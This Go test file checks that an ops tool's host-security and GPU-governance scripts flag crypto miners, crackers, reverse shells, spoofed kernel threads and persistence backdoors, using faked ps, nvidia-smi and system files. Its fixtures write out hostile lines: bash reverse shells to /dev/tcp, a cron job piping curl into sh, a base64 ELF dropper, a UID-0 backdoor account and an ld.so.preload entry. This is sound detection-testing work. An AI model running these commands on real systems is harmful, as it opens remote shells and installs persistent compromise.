package server

import (
	"encoding/json"
	"os"
	"os/exec"
	"path/filepath"
	"strings"
	"testing"
)

func extractInspectJSON(t *testing.T, out string) map[string]any {
	t.Helper()
	const fence = "```json\n"
	idx := strings.LastIndex(out, fence)
	if idx < 0 {
		t.Fatalf("missing json fence in output:\n%s", out)
	}
	rest := out[idx+len(fence):]
	end := strings.Index(rest, "\n```")
	if end < 0 {
		t.Fatalf("unterminated json fence in output:\n%s", out)
	}
	var payload map[string]any
	if err := json.Unmarshal([]byte(rest[:end]), &payload); err != nil {
		t.Fatalf("unmarshal json payload: %v\nraw=%s", err, rest[:end])
	}
	return payload
}

func checkStatusByID(t *testing.T, payload map[string]any, id string) (string, string) {
	t.Helper()
	checks, _ := payload["checks"].([]any)
	for _, raw := range checks {
		m, _ := raw.(map[string]any)
		if m["id"] == id {
			st, _ := m["status"].(string)
			dt, _ := m["detail"].(string)
			return st, dt
		}
	}
	t.Fatalf("check id=%q not found in payload checks=%#v", id, checks)
	return "", ""
}

func writeFakeBin(t *testing.T, dir, name, script string) {
	t.Helper()
	p := filepath.Join(dir, name)
	if err := os.WriteFile(p, []byte("#!/usr/bin/env sh\n"+script+"\n"), 0o755); err != nil {
		t.Fatalf("write fake %s: %v", name, err)
	}
}

func runSkillWithFakeBin(t *testing.T, scriptRel, fakeDir string, extraEnv ...string) map[string]any {
	t.Helper()
	if _, err := exec.LookPath("python3"); err != nil {
		t.Skip("python3 not available")
	}
	cmd := exec.Command("sh", scriptRel)
	env := append([]string{}, os.Environ()...)
	filtered := make([]string, 0, len(env)+len(extraEnv)+1)
	for _, kv := range env {
		if strings.HasPrefix(kv, "PATH=") {
			filtered = append(filtered, "PATH="+fakeDir+":"+strings.TrimPrefix(kv, "PATH="))
			continue
		}
		filtered = append(filtered, kv)
	}
	filtered = append(filtered, extraEnv...)
	cmd.Env = filtered
	out, err := cmd.CombinedOutput()
	if err != nil {
		t.Fatalf("run %s failed: %v\noutput:\n%s", scriptRel, err, string(out))
	}
	return extractInspectJSON(t, string(out))
}

func TestBuiltinMiningAndGPUAnomalyDetection(t *testing.T) {
	hostSecScript := filepath.Join("skills_builtin", "host-security", "scripts", "inspect.sh")
	gpuGovScript := filepath.Join("skills_builtin", "gpu-governance", "scripts", "inspect.sh")
	inspectHostScript := filepath.Join("skills_builtin", "inspect-host", "scripts", "inspect.sh")

	t.Run("host-security catches peakminer suffix, stratum args, and base64 ELF dropper", func(t *testing.T) {
		dir := t.TempDir()
		writeFakeBin(t, dir, "ps", `cat <<'EOF'
1255756 peakminer.99867 /hostopt/prl/peakminer.998677 --url stratum+tcp://169.58.15.247:8081 --coin pearl --devices 0
1255757 sh /bin/sh -c echo f0VMRgIBAQAAAAAAAAAAAAIAPgABAAAAkDgAAQAAAABAAAAAAAAAAMCM | base64 -d > /tmp/x
EOF`)
		payload := runSkillWithFakeBin(t, hostSecScript, dir, "DOOPS_INPUT_CHECK_PROXY=false", "DOOPS_INPUT_CHECK_UPDATES=false")
		if payload["status"] != "critical" {
			t.Fatalf("status = %v, want critical", payload["status"])
		}
		st, detail := checkStatusByID(t, payload, "sec.mining")
		if st != "critical" {
			t.Fatalf("sec.mining = %q (%s), want critical", st, detail)
		}
		if !strings.Contains(detail, "peakminer") {
			t.Fatalf("expected peakminer in sec.mining detail, got %q", detail)
		}
	})

	t.Run("renamed GPU miner (100% util + 287 MiB VRAM) alerts across gpu-governance, inspect-host, host-security", func(t *testing.T) {
		dir := t.TempDir()
		writeFakeBin(t, dir, "ps", `echo "4242 python3 /usr/bin/python3 worker.py"`)
		writeFakeBin(t, dir, "nvidia-smi", `
case "$*" in
  *query-compute-apps=gpu_uuid*)
    echo "GPU-3d3f5dc8-6ba4-bebe-4a09-2a18cd390223, 4242, /usr/bin/python3, 287"
    ;;
  *query-compute-apps*)
    echo "4242, /usr/bin/python3, 287"
    ;;
  *ecc.errors*)
    echo "0, NVIDIA A10, GPU-3d3f5dc8-6ba4-bebe-4a09-2a18cd390223, 100, 287, 23028, 61, 149, 0"
    ;;
  *)
    echo "0, NVIDIA A10, 100, 287, 23028, 61, 149, GPU-3d3f5dc8-6ba4-bebe-4a09-2a18cd390223"
    ;;
esac`)
		gpuPayload := runSkillWithFakeBin(t, gpuGovScript, dir)
		if gpuPayload["status"] != "warning" {
			t.Fatalf("gpu-governance status = %v, want warning", gpuPayload["status"])
		}
		if st, dt := checkStatusByID(t, gpuPayload, "gpu.anomaly"); st != "warning" {
			t.Fatalf("gpu.anomaly = %q (%s), want warning", st, dt)
		}

		hostPayload := runSkillWithFakeBin(t, inspectHostScript, dir)
		if st, dt := checkStatusByID(t, hostPayload, "host.gpu"); st != "warning" || !strings.Contains(dt, "高算力低显存") {
			t.Fatalf("host.gpu = %q (%s), want warning with 高算力低显存", st, dt)
		}

		secPayload := runSkillWithFakeBin(t, hostSecScript, dir, "DOOPS_INPUT_CHECK_PROXY=false", "DOOPS_INPUT_CHECK_UPDATES=false")
		if st, dt := checkStatusByID(t, secPayload, "sec.mining"); st != "warning" || !strings.Contains(dt, "高算力低显存") {
			t.Fatalf("host-security sec.mining = %q (%s), want warning with 高算力低显存", st, dt)
		}
	})

	t.Run("known GPU miner process name escalates to critical", func(t *testing.T) {
		dir := t.TempDir()
		writeFakeBin(t, dir, "nvidia-smi", `
case "$*" in
  *query-compute-apps=gpu_uuid*)
    echo "GPU-3d3f5dc8-6ba4-bebe-4a09-2a18cd390223, 9985, /hostopt/prl/peakminer.998677, 278"
    ;;
  *query-compute-apps*)
    echo "9985, /hostopt/prl/peakminer.998677, 278"
    ;;
  *ecc.errors*)
    echo "0, NVIDIA A10, GPU-3d3f5dc8-6ba4-bebe-4a09-2a18cd390223, 100, 278, 23028, 61, 149, 0"
    ;;
  *)
    echo "0, NVIDIA A10, 100, 278, 23028, 61, 149, GPU-3d3f5dc8-6ba4-bebe-4a09-2a18cd390223"
    ;;
esac`)
		gpuPayload := runSkillWithFakeBin(t, gpuGovScript, dir)
		if gpuPayload["status"] != "critical" {
			t.Fatalf("gpu-governance status = %v, want critical", gpuPayload["status"])
		}
		if st, _ := checkStatusByID(t, gpuPayload, "gpu.anomaly"); st != "critical" {
			t.Fatalf("gpu.anomaly = %q, want critical", st)
		}

		hostPayload := runSkillWithFakeBin(t, inspectHostScript, dir)
		if st, dt := checkStatusByID(t, hostPayload, "host.gpu"); st != "critical" || !strings.Contains(dt, "peakminer") {
			t.Fatalf("host.gpu = %q (%s), want critical with peakminer", st, dt)
		}
	})

	t.Run("normal high-util AI training workload (80% VRAM) stays pass", func(t *testing.T) {
		dir := t.TempDir()
		writeFakeBin(t, dir, "nvidia-smi", `
case "$*" in
  *query-compute-apps=gpu_uuid*)
    echo "GPU-3d3f5dc8-6ba4-bebe-4a09-2a18cd390223, 7777, /usr/bin/python3, 18500"
    ;;
  *query-compute-apps*)
    echo "7777, /usr/bin/python3, 18500"
    ;;
  *ecc.errors*)
    echo "0, NVIDIA A10, GPU-3d3f5dc8-6ba4-bebe-4a09-2a18cd390223, 100, 18500, 23028, 68, 145, 0"
    ;;
  *)
    echo "0, NVIDIA A10, 100, 18500, 23028, 68, 145, GPU-3d3f5dc8-6ba4-bebe-4a09-2a18cd390223"
    ;;
esac`)
		gpuPayload := runSkillWithFakeBin(t, gpuGovScript, dir)
		if gpuPayload["status"] != "pass" {
			t.Fatalf("gpu-governance status = %v, want pass", gpuPayload["status"])
		}
		if st, dt := checkStatusByID(t, gpuPayload, "gpu.anomaly"); st != "pass" {
			t.Fatalf("gpu.anomaly = %q (%s), want pass", st, dt)
		}

		hostPayload := runSkillWithFakeBin(t, inspectHostScript, dir)
		if st, dt := checkStatusByID(t, hostPayload, "host.gpu"); st != "pass" {
			t.Fatalf("host.gpu = %q (%s), want pass", st, dt)
		}
	})

	t.Run("host-security detects renamed CPU high-compute low-memory cracker while ignoring benign compiler", func(t *testing.T) {
		dir := t.TempDir()
		writeFakeBin(t, dir, "ps", `cat <<'EOF'
5501 s 380.5 14200 420 /tmp/s --threads 4
EOF`)
		secPayload := runSkillWithFakeBin(t, hostSecScript, dir, "DOOPS_INPUT_CHECK_PROXY=false", "DOOPS_INPUT_CHECK_UPDATES=false")
		if secPayload["status"] != "critical" {
			t.Fatalf("status = %v, want critical for /tmp/s high-CPU low-RSS cracker", secPayload["status"])
		}
		if st, dt := checkStatusByID(t, secPayload, "sec.mining"); st != "critical" || !strings.Contains(dt, "高算力低内存") {
			t.Fatalf("sec.mining = %q (%s), want critical with 高算力低内存", st, dt)
		}

		// Benign compiler with high CPU and low RSS must NOT trigger false positive
		dir2 := t.TempDir()
		writeFakeBin(t, dir2, "ps", `cat <<'EOF'
5502 cc1 390.0 95000 300 /usr/libexec/gcc/x86_64-linux-gnu/11/cc1 -O2 main.c
EOF`)
		cleanPayload := runSkillWithFakeBin(t, hostSecScript, dir2, "DOOPS_INPUT_CHECK_PROXY=false", "DOOPS_INPUT_CHECK_UPDATES=false")
		if st, dt := checkStatusByID(t, cleanPayload, "sec.mining"); st != "pass" {
			t.Fatalf("benign cc1 triggered sec.mining = %q (%s), want pass", st, dt)
		}
	})

	t.Run("untrusted GPU compute path (/opt/prl/renamed or SRBMiner-MULTI) escalates to critical", func(t *testing.T) {
		dir := t.TempDir()
		writeFakeBin(t, dir, "ps", `echo "8801 worker 10.0 30000 500 /opt/prl/worker --devices 0"`)
		writeFakeBin(t, dir, "nvidia-smi", `
case "$*" in
  *query-compute-apps=gpu_uuid*)
    echo "GPU-3d3f5dc8-6ba4-bebe-4a09-2a18cd390223, 8801, /opt/prl/worker, 310"
    ;;
  *query-compute-apps*)
    echo "8801, /opt/prl/worker, 310"
    ;;
  *ecc.errors*)
    echo "0, NVIDIA A100, GPU-3d3f5dc8-6ba4-bebe-4a09-2a18cd390223, 98, 310, 40960, 62, 220, 0"
    ;;
  *)
    echo "0, NVIDIA A100, 98, 310, 40960, 62, 220, GPU-3d3f5dc8-6ba4-bebe-4a09-2a18cd390223"
    ;;
esac`)
		gpuPayload := runSkillWithFakeBin(t, gpuGovScript, dir)
		if st, dt := checkStatusByID(t, gpuPayload, "gpu.anomaly"); st != "critical" {
			t.Fatalf("gpu-governance gpu.anomaly = %q (%s), want critical for untrusted /opt/prl/worker", st, dt)
		}
		hostPayload := runSkillWithFakeBin(t, inspectHostScript, dir)
		if st, dt := checkStatusByID(t, hostPayload, "host.gpu"); st != "critical" {
			t.Fatalf("inspect-host host.gpu = %q (%s), want critical for untrusted /opt/prl/worker", st, dt)
		}
		secPayload := runSkillWithFakeBin(t, hostSecScript, dir, "DOOPS_INPUT_CHECK_PROXY=false", "DOOPS_INPUT_CHECK_UPDATES=false")
		if st, dt := checkStatusByID(t, secPayload, "sec.mining"); st != "critical" {
			t.Fatalf("host-security sec.mining = %q (%s), want critical for untrusted /opt/prl/worker", st, dt)
		}
	})

	t.Run("legitimate /opt/<app>/venv/bin/python GPU service stays pass without false positive", func(t *testing.T) {
		dir := t.TempDir()
		writeFakeBin(t, dir, "ps", `echo "7453 python /opt/sensenova-u1-api/venv/bin/python server.py"`)
		writeFakeBin(t, dir, "nvidia-smi", `
case "$*" in
  *query-compute-apps=gpu_uuid*)
    echo "GPU-3d3f5dc8-6ba4-bebe-4a09-2a18cd390223, 7453, /opt/sensenova-u1-api/venv/bin/python, 520"
    ;;
  *query-compute-apps*)
    echo "7453, /opt/sensenova-u1-api/venv/bin/python, 520"
    ;;
  *ecc.errors*)
    echo "0, NVIDIA L40S, GPU-3d3f5dc8-6ba4-bebe-4a09-2a18cd390223, 8, 520, 46068, 42, 70, 0"
    ;;
  *)
    echo "0, NVIDIA L40S, 8, 520, 46068, 42, 70, GPU-3d3f5dc8-6ba4-bebe-4a09-2a18cd390223"
    ;;
esac`)
		gpuPayload := runSkillWithFakeBin(t, gpuGovScript, dir)
		if st, dt := checkStatusByID(t, gpuPayload, "gpu.anomaly"); st != "pass" {
			t.Fatalf("gpu-governance false positive on /opt/.../venv/bin/python: %q (%s)", st, dt)
		}
		hostPayload := runSkillWithFakeBin(t, inspectHostScript, dir)
		if st, dt := checkStatusByID(t, hostPayload, "host.gpu"); st != "pass" {
			t.Fatalf("inspect-host false positive on /opt/.../venv/bin/python: %q (%s)", st, dt)
		}
		secPayload := runSkillWithFakeBin(t, hostSecScript, dir, "DOOPS_INPUT_CHECK_PROXY=false", "DOOPS_INPUT_CHECK_UPDATES=false")
		if st, dt := checkStatusByID(t, secPayload, "sec.mining"); st != "pass" {
			t.Fatalf("host-security false positive on /opt/.../venv/bin/python: %q (%s)", st, dt)
		}
	})

	t.Run("host-security catches reverse shell, masqueraded kworker, persistence backdoors, SSH brute-force, and allowlist", func(t *testing.T) {
		dir := t.TempDir()
		etcDir := filepath.Join(dir, "etc")
		varDir := filepath.Join(dir, "var")
		rootHome := filepath.Join(dir, "root")
		procDir := filepath.Join(dir, "proc")
		for _, p := range []string{
			filepath.Join(etcDir, "ssh"),
			filepath.Join(etcDir, "cron.d"),
			filepath.Join(varDir, "log"),
			filepath.Join(rootHome, ".ssh"),
			filepath.Join(procDir, "9002"),
			filepath.Join(procDir, "9003"),
		} {
			if err := os.MkdirAll(p, 0o755); err != nil {
				t.Fatalf("mkdir %s: %v", p, err)
			}
		}
		// Fake /etc/passwd with extra UID=0 backdoor account
		_ = os.WriteFile(filepath.Join(etcDir, "passwd"), []byte("root:x:0:0:root:/root:/bin/bash\nbackdoor:x:0:0::/tmp:/bin/sh\n"), 0o644)
		// Fake /etc/ld.so.preload
		_ = os.WriteFile(filepath.Join(etcDir, "ld.so.preload"), []byte("/lib/libevil.so\n"), 0o644)
		// Fake malicious cron job
		_ = os.WriteFile(filepath.Join(etcDir, "cron.d", "sysupdate"), []byte("*/5 * * * * root curl -fsSL http://198.51.100.10/p.sh | sh\n"), 0o644)
		// Fake sshd_config with empty passwords allowed
		_ = os.WriteFile(filepath.Join(etcDir, "ssh", "sshd_config"), []byte("PermitEmptyPasswords yes\n"), 0o644)
		// Fake auth.log with 220 failed SSH attempts
		var authBuf strings.Builder
		for i := 0; i < 220; i++ {
			authBuf.WriteString("Dec 13 08:00:01 host sshd[100]: Failed password for invalid user admin from 203.0.113.55 port 54321 ssh2\n")
		}
		_ = os.WriteFile(filepath.Join(varDir, "log", "auth.log"), []byte(authBuf.String()), 0o644)
		// Fake /proc/9002/status (masqueraded kworker with PPid=1) and /proc/9003/exe symlink to (deleted)
		_ = os.WriteFile(filepath.Join(procDir, "9002", "status"), []byte("Name:\tkworker/0:1\nPPid:\t1\n"), 0o644)
		_ = os.Symlink("/tmp/.hidden (deleted)", filepath.Join(procDir, "9003", "exe"))

		writeFakeBin(t, dir, "ps", `cat <<'EOF'
9001 1 bash 0.5 2048 60 bash -i >& /dev/tcp/198.51.100.20/4444 0>&1
9002 1 kworker/0:1 0.5 2048 60 /var/tmp/fake-kworker
9003 1 runner 0.5 2048 60 /tmp/.hidden
9004 1 benign_tmp 0.5 2048 60 /tmp/benign_tmp
EOF`)
		writeFakeBin(t, dir, "ss", `
if echo "$*" | grep -q "established"; then
  echo "0 0 10.0.0.5:41234 198.51.100.30:3333"
else
  echo "0 128 0.0.0.0:22 0.0.0.0:*"
fi`)

		secPayload := runSkillWithFakeBin(t, hostSecScript, dir,
			"DOOPS_INPUT_CHECK_UPDATES=false",
			"DOOPS_INPUT_ALLOWLIST_PROCESSES=benign_tmp",
			"DOOPS_SEC_PROC_ROOT="+procDir,
			"DOOPS_SEC_ETC_ROOT="+etcDir,
			"DOOPS_SEC_VAR_ROOT="+varDir,
			"DOOPS_SEC_ROOT_HOME="+rootHome,
		)
		if st, dt := checkStatusByID(t, secPayload, "sec.process"); st != "critical" || !strings.Contains(dt, "反弹 Shell") || !strings.Contains(dt, "伪装内核线程") || !strings.Contains(dt, "(deleted)") {
			t.Fatalf("sec.process = %q (%s), want critical with reverse shell, spoofed kworker, and deleted exe", st, dt)
		}
		if _, dt := checkStatusByID(t, secPayload, "sec.process"); strings.Contains(dt, "benign_tmp") {
			t.Fatalf("allowlisted process benign_tmp should be suppressed, got %s", dt)
		}
		if st, dt := checkStatusByID(t, secPayload, "sec.persistence"); st != "critical" || !strings.Contains(dt, "backdoor") || !strings.Contains(dt, "ld.so.preload") || !strings.Contains(dt, "sysupdate") {
			t.Fatalf("sec.persistence = %q (%s), want critical with backdoor UID=0, ld.so.preload, and malicious cron", st, dt)
		}
		if st, dt := checkStatusByID(t, secPayload, "sec.proxy"); st != "critical" || !strings.Contains(dt, "198.51.100.30:3333") {
			t.Fatalf("sec.proxy = %q (%s), want critical outbound mining/C2 port 3333", st, dt)
		}
		if st, dt := checkStatusByID(t, secPayload, "sec.ssh"); st != "critical" || !strings.Contains(dt, "PermitEmptyPasswords") {
			t.Fatalf("sec.ssh = %q (%s), want critical PermitEmptyPasswords", st, dt)
		}
		if st, dt := checkStatusByID(t, secPayload, "sec.auth"); st != "warning" || !strings.Contains(dt, "203.0.113.55") {
			t.Fatalf("sec.auth = %q (%s), want warning with brute-force IP 203.0.113.55", st, dt)
		}
		if _, ok := secPayload["baseline"].(map[string]any); !ok {
			t.Fatalf("expected baseline fingerprint object in payload")
		}
	})

	t.Run("host-security POSIX sh fallback works without python3", func(t *testing.T) {
		dir := t.TempDir()
		binDir := filepath.Join(dir, "bin")
		etcDir := filepath.Join(dir, "etc")
		_ = os.MkdirAll(binDir, 0o755)
		_ = os.MkdirAll(filepath.Join(etcDir, "ssh"), 0o755)
		_ = os.WriteFile(filepath.Join(etcDir, "passwd"), []byte("root:x:0:0::/root:/bin/sh\nevil0:x:0:0::/tmp:/bin/sh\n"), 0o644)
		_ = os.WriteFile(filepath.Join(etcDir, "ssh", "sshd_config"), []byte("PermitRootLogin yes\n"), 0o644)
		// Symlink only basic POSIX tools into binDir (explicitly omitting python3).
		for _, tool := range []string{"sh", "cat", "grep", "awk", "sed", "tr", "head", "wc", "paste", "printf"} {
			if p, err := exec.LookPath(tool); err == nil {
				_ = os.Symlink(p, filepath.Join(binDir, tool))
			}
		}
		writeFakeBin(t, binDir, "ps", `cat <<'EOF'
501 xmrig /tmp/xmrig --url stratum+tcp://pool.example:3333
502 bash bash -i >& /dev/tcp/198.51.100.99/4444 0>&1
EOF`)
		cmd := exec.Command("/bin/sh", hostSecScript)
		cmd.Env = []string{
			"PATH=" + binDir,
			"DOOPS_SEC_ETC_ROOT=" + etcDir,
			"DOOPS_TARGET_CLUSTER=test-cluster",
			"DOOPS_TARGET_INSTANCE=legacy-centos",
		}
		out, err := cmd.CombinedOutput()
		if err != nil {
			t.Fatalf("POSIX sh fallback failed: %v\n%s", err, string(out))
		}
		payload := extractInspectJSON(t, string(out))
		if payload["runtime_mode"] != "posix_sh_fallback" {
			t.Fatalf("expected runtime_mode=posix_sh_fallback, got %v", payload["runtime_mode"])
		}
		if st, _ := checkStatusByID(t, payload, "sec.mining"); st != "critical" {
			t.Fatalf("fallback sec.mining = %q, want critical", st)
		}
		if st, _ := checkStatusByID(t, payload, "sec.process"); st != "critical" {
			t.Fatalf("fallback sec.process = %q, want critical", st)
		}
		if st, _ := checkStatusByID(t, payload, "sec.persistence"); st != "critical" {
			t.Fatalf("fallback sec.persistence = %q, want critical", st)
		}
	})
}
